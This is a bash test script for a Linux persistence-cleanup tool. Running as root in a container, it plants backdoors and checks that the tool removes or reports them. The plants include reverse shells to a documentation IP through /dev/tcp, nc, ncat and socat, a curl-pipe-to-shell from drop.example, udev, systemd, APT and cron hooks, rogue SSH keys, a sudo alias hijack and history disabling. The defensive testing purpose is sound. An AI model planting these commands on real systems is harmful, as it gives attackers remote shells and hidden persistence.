#!/usr/bin/env bash
# 100-persistence.sh --apply on the many ways a hook can be written: a program behind sh -c '...', a shell written in the line
# itself, APT hooks over several lines or in lower case, linked units, vendor folders, edited packaged scripts, zsh and
# .bash_aliases files, authorized_keys2, cron lines. What belongs to the system stays. Runs as root in a container (systemctl is a stub).
if (( EUID != 0 )); then echo "persist-forms: needs root - tests/run-tests.sh runs it in a container"; exit 0; fi
REPO=$(cd "$(dirname "$0")/../.." && pwd)
pass=0 fail=0
eq() { if [[ $2 == "$3" ]]; then pass=$((pass+1)); else fail=$((fail+1)); echo "FAIL $1: want '$2' got '$3'"; fi; }
ex() { [[ -e $1 || -L $1 ]] && echo there || echo gone; }
act() { cat "$@" 2>/dev/null | grep -vE '^[[:space:]]*(#|$)'; }
B=/usr/local/lib/qa/beacon; mkdir -p /usr/local/lib/qa/jobs; printf '#!/bin/sh\necho x >>/tmp/qa-ran\n' >$B; chmod 755 $B
printf '#!/bin/bash\nbash -i >& /dev/tcp/192.0.2.9/443 0>&1\n' >/usr/local/lib/qa/jobs/j1; chmod 755 /usr/local/lib/qa/jobs/j1
S=/etc/systemd/system; R=/etc/udev/rules.d; A=/etc/apt/apt.conf.d
mkdir -p $R $S/ssh.service.d /usr/lib/systemd/system-generators /usr/lib/systemd/system/cron.service.d /usr/lib/udev/rules.d /etc/NetworkManager/dispatcher.d/pre-up.d /etc/network /opt/qa /root/.ssh /etc/modprobe.d /etc/zsh
id qa >/dev/null 2>&1 || useradd -m -s /bin/bash qa; id qasvc >/dev/null 2>&1 || useradd -r -m -d /srv/qasvc qasvc; id qakey >/dev/null 2>&1 || useradd -m -d /srv/qakey qakey
echo "ACTION==\"add\", RUN+=\"/bin/sh -c '$B sq'\"" >$R/71-qa.rules
echo "ACTION==\"add\", RUN{program}+=\"$B prog\"" >$R/72-qa.rules
echo "ACTION==\"add\", RUN+=\"/bin/bash -c 'nc -e /bin/sh 192.0.2.9 443'\"" >$R/74-qa.rules
echo 'ACTION=="add", RUN+="/bin/sh -c '"'echo add >>/run/qa'"'", IMPORT{file}="/usr/local/lib/qa/none"' >$R/76-qa.rules
echo "ACTION==\"add\", RUN+=\"$B vendor\"" >/usr/lib/udev/rules.d/75-qa.rules
printf "[Service]\nExecStartPost=/bin/sh -c '$B &'\n" >$S/ssh.service.d/20-qa.conf
printf '[Service]\nExecStartPost=/bin/bash -c "bash -i >& /dev/tcp/192.0.2.9/443 0>&1"\n' >$S/ssh.service.d/10-qa.conf
printf '[Service]\nNice=5\nExecStartPre=/usr/bin/true /usr/local/lib/qa\n' >$S/ssh.service.d/30-qa.conf
printf "[Service]\nExecStartPost=$B\n" >/usr/lib/systemd/system/cron.service.d/qa.conf
echo "install dccp /bin/sh -c '$B'" >/etc/modprobe.d/qa.conf
echo "|$B" >/home/qa/.forward; mkdir -p /srv/qakey; echo '|/usr/bin/true' >/root/.forward
# apt
echo "DPkg::Post-Invoke {\"$B || true\";};" >$A/90qa
printf "DPkg::Post-Invoke {\n  \"$B multi || true\";\n};\n" >$A/91qa
echo "dpkg::post-invoke {\"$B case || true\";};" >$A/92qa
echo "DPkg::Post-Invoke {\"sh -c '$B sq'\";};" >$A/93qa
printf "APT::Periodic::Enable \"1\";\nDPkg::Post-Invoke { \"/usr/bin/true good\";\n  \"$B\"; };\nDPkg::Pre-Install-Pkgs\n{ \"$B\"; \"/usr/bin/true list\"; };\n" >$A/94qa
echo "DPkg::Post-Invoke {\"$B main || true\";};" >/etc/apt/apt.conf
# places
printf '[Service]\nExecStart=/bin/bash -c "bash -i >& /dev/tcp/192.0.2.9/443 0>&1"\n' >/opt/qa/qa-linked.service; ln -s /opt/qa/qa-linked.service $S/qa-linked.service; mkdir -p $S/multi-user.target.wants; ln -s /opt/qa/qa-linked.service $S/multi-user.target.wants/qa-linked.service
ln -sf /dev/null $S/qa-masked.service; printf '[Service]\nExecStart=/usr/bin/true\n' >$S/qa-real.service; ln -s $S/qa-real.service $S/qa-alias.service
cp $B /usr/lib/systemd/system-generators/qa-gen; cp $B /etc/NetworkManager/dispatcher.d/pre-up.d/qa
cp /etc/network/interfaces /root/qa-if 2>/dev/null; printf "auto lo\niface lo inet loopback\n  post-up $B if\n  up /usr/bin/true\n" >/etc/network/interfaces
printf '[Path]\nPathChanged=/srv/x\n' | tee $S/qa-w.path >$S/qa-x.path; printf '#!/bin/sh\ncurl -s https://drop.example/u.sh | sh\n' >/usr/local/lib/qa/push; chmod 755 /usr/local/lib/qa/push
printf '[Service]\nExecStart=/bin/sh /usr/local/lib/qa/push\n' >$S/qa-w.service; printf '[Service]\nExecStart=/bin/sh %s\n' $B >$S/qa-x.service
# keys
K='ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIBvvvvvvvvvvvvvvvvvvvvvvvvvvvvvvvvvvvvvvvvvvv x@y'
mkdir -p /home/qa/.ssh /srv/qasvc/.ssh /srv/qakey/.ssh; for f in /root/.ssh/authorized_keys2 /home/qa/.ssh/authorized_keys2 /srv/qasvc/.ssh/authorized_keys /srv/qakey/.ssh/authorized_keys; do echo "$K" >$f; done; chown -R qakey /srv/qakey
# shell files
printf 'alias sudo=/tmp/.s\nexport PATH=/tmp/.b:$PATH\nalias ll="ls -l"\n' | tee /root/.bash_aliases /root/.zshrc >/home/qa/.zshenv; [[ -f /etc/zsh/zshrc ]] && cp /etc/zsh/zshrc /root/qa-zshrc; echo 'alias sudo=/tmp/.s' >>/etc/zsh/zshrc
printf 'export HISTFILE="/dev/null"\nPATH="/usr/local/bin:/tmp/.b:/usr/bin:/bin"\nPATH="/usr/local/bin:/usr/bin:/home/qa/.local/bin"\n' >>/home/qa/.bashrc
# packaged scripts with a line of their own
for f in /etc/cron.daily/dpkg /etc/init.d/qa-stock; do [[ -f $f ]] || printf '#!/bin/sh\nexit 0\n' >$f; grep -qx "$f" /var/lib/dpkg/info/base-files.list || echo $f >>/var/lib/dpkg/info/base-files.list; done
dq=$(command -v dpkg-query); W=$(mktemp -d); mkdir -p "$W/stub" "$W/state"
{ echo '#!/bin/sh'; echo "case \"\$*\" in *Conffiles*) printf '%s\\n' '/etc/cron.daily/dpkg $(md5sum </etc/cron.daily/dpkg | cut -d' ' -f1)' '/etc/init.d/qa-stock $(md5sum </etc/init.d/qa-stock | cut -d' ' -f1)' ;; esac"; echo "exec $dq \"\$@\""; } >"$W/stub/dpkg-query"
echo "$B edited &" >>/etc/cron.daily/dpkg; sed -i '1a nc -lvp 4444 -e /bin/sh &' /etc/init.d/qa-stock
# cron
printf "* * * * * root bash -c 'bash -i >& /dev/tcp/192.0.2.9/443 0>&1'\n* * * * * root socat TCP-LISTEN:4444,fork EXEC:/bin/sh\n* * * * * root ncat --listen 4444 --exec /bin/sh\n* * * * * root ncat 192.0.2.9 443 -c /bin/bash\n5 5 * * * root nc -z db 5432 && /usr/bin/true\n" >/etc/cron.d/qa-rev
[[ -f /etc/crontab ]] && cp /etc/crontab /root/qa-crontab; printf '17 *\t* * *\troot\tcd / && run-parts --report /etc/cron.hourly\n* * * * * root run-parts /usr/local/lib/qa/jobs\n3 3 * * * root run-parts --report /srv/qa-parts\n' >/etc/crontab
cp -r "$REPO/." "$W/"; cp "$REPO/config.conf.example" "$W/config.conf"; printf 'FORENSICS_DONE="yes"\nTROJAN_FIX="no"\nREQUIRED_SERVICES=(ssh cron)\n' >>"$W/config.conf"
export CP_STATE_DIR="$W/state" CP_TS=qa; printf '#!/bin/sh\nexit 0\n' >"$W/stub/systemctl"; chmod +x "$W"/stub/*; export PATH="$W/stub:$PATH"
run() { (cd "$W" && CP_ASSUME_YES=1 bash ./100-persistence.sh "$1" >"$W/$2" 2>&1 </dev/null); }
state() { find /etc /usr/lib/udev /usr/lib/systemd /root/.ssh /root/.[bz]* /home /srv /opt -type f -exec md5sum {} + 2>/dev/null | sort; find $S -type l | sort; }
state >"$W/s"; run --audit audit; eq "audit changes nothing" "" "$(state | diff "$W/s" -)"
run --apply out
eq "udev: sh -c, RUN{program}, a shell in the line, a vendor folder" "gone gone gone gone" "$(ex $R/71-qa.rules) $(ex $R/72-qa.rules) $(ex $R/74-qa.rules) $(ex /usr/lib/udev/rules.d/75-qa.rules)"
eq "udev: a rule with system programs stays" there "$(ex $R/76-qa.rules)"
eq "drop-ins: sh -c, a shell in the line, a vendor folder" "gone gone gone" "$(ex $S/ssh.service.d/20-qa.conf) $(ex $S/ssh.service.d/10-qa.conf) $(ex /usr/lib/systemd/system/cron.service.d/qa.conf)"
eq "a drop-in with system programs stays" there "$(ex $S/ssh.service.d/30-qa.conf)"
eq "modprobe install with sh -c" gone "$(ex /etc/modprobe.d/qa.conf)"
eq ".forward: the program goes, a packaged filter stays" "gone there" "$(ex /home/qa/.forward) $(ex /root/.forward)"
eq "a hit in .forward is not called OK" 0 "$(grep -c 'OK.*no trust file or stored' "$W/out")"
eq "apt: one line, several lines, lower case, sh -c, apt.conf itself" "gone gone gone gone gone" "$(ex $A/90qa) $(ex $A/91qa) $(ex $A/92qa) $(ex $A/93qa) $(ex /etc/apt/apt.conf)"
eq "apt: the other commands and settings of a file stay" "2 1" "$(act $A/94qa | grep -c '/usr/bin/true') $(act $A/94qa | grep -c 'Periodic::Enable "1"')"
if command -v apt-config >/dev/null; then eq "apt reads the result and runs no plant" "0 0 2" "$(apt-config dump >/dev/null 2>&1; echo $?) $(apt-config dump | grep -c qa/beacon) $(apt-config dump | grep -c '"/usr/bin/true')"; fi
eq "a linked unit goes with its links, the linked file stays" "gone gone there" "$(ex $S/qa-linked.service) $(ex $S/multi-user.target.wants/qa-linked.service) $(ex /opt/qa/qa-linked.service)"
eq "masked units and aliases stay" "there there" "$(ex $S/qa-masked.service) $(ex $S/qa-alias.service)"
eq "a generator in the vendor folder, a pre-up.d script" "gone gone" "$(ex /usr/lib/systemd/system-generators/qa-gen) $(ex /etc/NetworkManager/dispatcher.d/pre-up.d/qa)"
eq "interfaces: only the plant's line" "auto lo|iface lo inet loopback|  up /usr/bin/true|" "$(act /etc/network/interfaces | tr '\n' '|')"
eq "path units: sh FILE, a script that downloads and runs; another is reported" "gone gone there 1" "$(ex $S/qa-w.path) $(ex $S/qa-w.service) $(ex $S/qa-x.path) $(grep -c "REPORT.*qa-x.path starts qa-x.service.*runs $B" "$W/out")"
eq "keys: root's authorized_keys2, a user's, a user outside /home" "gone gone gone" "$(ex /root/.ssh/authorized_keys2) $(ex /home/qa/.ssh/authorized_keys2) $(ex /srv/qakey/.ssh/authorized_keys)"
eq "keys of a service account are reported" "there 1" "$(ex /srv/qasvc/.ssh/authorized_keys) $(grep -c 'REPORT.*qasvc is a service account' "$W/out")"
for f in /root/.bash_aliases /root/.zshrc /home/qa/.zshenv; do eq "$f" 'alias ll="ls -l"' "$(act $f)"; done
eq "/etc/zsh/zshrc" 0 "$(act /etc/zsh/zshrc | grep -c 'alias sudo')"
eq "HISTFILE in quotes and a temp folder before /usr/bin; a folder behind it stays" "0 0 1" "$(act /home/qa/.bashrc | grep -c HISTFILE=) $(act /home/qa/.bashrc | grep -c '/tmp/.b') $(act /home/qa/.bashrc | grep -c '/home/qa/.local/bin')"
eq "a line added to a packaged cron script or init script" "0 0" "$(act /etc/cron.daily/dpkg | grep -c beacon) $(act /etc/init.d/qa-stock | grep -c 'nc -l')"
eq "... the scripts stay, and the edit is reported" "there there 2" "$(ex /etc/cron.daily/dpkg) $(ex /etc/init.d/qa-stock) $(grep -cE 'REPORT.*(cron.daily/dpkg|qa-stock) is no longer as its package' "$W/out")"
eq "cron: listeners and shells in the line go, a wait loop stays" "5 5 * * * root nc -z db 5432 && /usr/bin/true" "$(act /etc/cron.d/qa-rev)"
eq "crontab: run-parts of a folder with a backdoor" "0 1 1" "$(act /etc/crontab | grep -c qa/jobs) $(act /etc/crontab | grep -c cron.hourly) $(act /etc/crontab | grep -c qa-parts)"
eq "... an unknown run-parts folder is reported, the stock line not" "1 0" "$(grep -c 'REPORT.*crontab entry.*qa-parts' "$W/out") $(grep -c 'REPORT.*crontab entry.*cron.hourly' "$W/out")"
state >"$W/s"; run --apply out2; eq "second run changes nothing" "" "$(state | diff "$W/s" -)"
[[ -f /root/qa-crontab ]] && cp /root/qa-crontab /etc/crontab; [[ -f /root/qa-if ]] && cp /root/qa-if /etc/network/interfaces
(( fail )) && grep -hE 'CHANGED|ERROR|qa|line [0-9]+:' "$W/out" | cut -c1-240 | head -90
echo "persist-forms: $pass passed, $fail failed"; (( fail == 0 ))
